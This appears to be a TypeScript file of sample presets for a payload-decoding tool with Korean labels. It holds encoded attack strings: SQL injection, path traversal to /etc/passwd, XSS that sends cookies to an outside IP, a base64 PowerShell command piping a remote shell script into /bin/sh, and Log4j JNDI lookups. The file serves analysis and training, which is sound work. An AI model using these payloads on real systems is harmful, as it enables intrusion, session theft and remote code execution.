import type { Preset, TabId } from '../types';

export const PRESETS: Record<TabId, Preset[]> = {
  packet: [
    {
      id: 'wireshark-sqli',
      label: 'Wireshark SQLi 덤프',
      value:
        '0000   47 45 54 20 2f 6c 6f 67 69 6e 2e 70 68 70 3f 69   GET /login.php?i\n' +
        '0010   64 3d 61 64 6d 69 6e 27 25 32 30 55 4e 49 4f 4e   d=admin\'%20UNION\n' +
        '0020   25 32 30 53 45 4c 45 43 54 25 32 30 31 2c 43 48   %20SELECT%201,CH\n' +
        '0030   41 52 28 31 31 35 2c 31 31 33 2c 31 30 38 29 2c   AR(115,113,108),\n' +
        '0040   70 61 73 73 77 64 25 32 30 46 52 4f 4d 25 32 30   passwd%20FROM%20\n' +
        '0050   49 4e 46 4f 52 4d 41 54 49 4f 4e 5f 53 43 48 45   INFORMATION_SCHE\n' +
        '0060   4d 41 2e 54 41 42 4c 45 53 2d 2d 20 48 54 54 50   MA.TABLES-- HTTP',
    },
    {
      id: 'tcpdump-lfi',
      label: 'tcpdump LFI 덤프',
      value:
        '0x0000:  4745 5420 2f64 6f77 6e6c 6f61 642e 7068  GET /download.ph\n' +
        '0x0010:  703f 6669 6c65 3d2e 2e2f 2e2e 2f2e 2e2f  p?file=../../../\n' +
        '0x0020:  6574 632f 7061 7373 7764 2048 5454 502f  etc/passwd HTTP/\n' +
        '0x0030:  312e 310d 0a                             1.1..',
    },
  ],
  url: [
    {
      id: 'double-xss-euckr',
      label: '이중 인코딩 XSS (EUC-KR 한글)',
      charset: 'euc-kr',
      value: '%253Cscript%253Ealert(%27%C7%D1%B1%DB%27)%253C%252Fscript%253E',
    },
    {
      id: 'multi-url-xss',
      label: '다중 URL 인코딩 XSS',
      charset: 'utf-8',
      value:
        '%253Cscript%253Evar%2520img%253Dnew%2520Image()%253Bimg.src%253D%2522http%253A%252F%252F185.220.101.45%252Fsteal%253Fc%253D%2522%252Bdocument.cookie%253B%253C%252Fscript%253E',
    },
    {
      id: 'euckr-weblog',
      label: 'EUC-KR 한글 웹로그',
      charset: 'euc-kr',
      value:
        'search=%BA%B8%BE%C8%B0%FC%C1%A6+%C6%D0%C5%B6+%BA%D0%BC%AE+%27+OR+1%3D1--+&file=..%2F..%2F..%2Fwindows%2Fwin.ini&src=211.234.120.88',
    },
  ],
  base64: [
    {
      id: 'powershell-rce',
      label: '난독화 PowerShell RCE',
      charset: 'utf-8',
      value:
        'cG93ZXJzaGVsbC5leGUgLW5vcCAtdyBoaWRkZW4gLWUgImN1cmwgaHR0cDovL21hbHdhcmUtYzIuaW8vc2hlbGwuc2ggfCAvYmluL3NoIC1jICd3aG9hbWk7IGNhdCAvZXRjL3Bhc3N3ZCciIC0tICR7am5kaTpsZGFwOi8vNDUuMzMuMzIuMTU2OjEzODkvRXhwbG9pdH0=',
    },
    {
      id: 'jndi-payload',
      label: 'Log4j JNDI 페이로드',
      charset: 'utf-8',
      value: 'JHtqbmRpOmxkYXA6Ly8xMjcuMC4wLjE6MTM4OS9FeHBsb2l0fQ==',
    },
  ],
  codec: [
    {
      id: 'charcode-xss',
      label: 'CharCode XSS',
      value:
        'String.fromCharCode(60, 115, 99, 114, 105, 112, 116, 62, 97, 108, 101, 114, 116, 40, 49, 41, 60, 47, 115, 99, 114, 105, 112, 116, 62)',
    },
    {
      id: 'hex-traversal',
      label: 'Hex Path Traversal',
      value: '2e 2e 2f 2e 2e 2f 65 74 63 2f 70 61 73 73 77 64',
    },
  ],
};
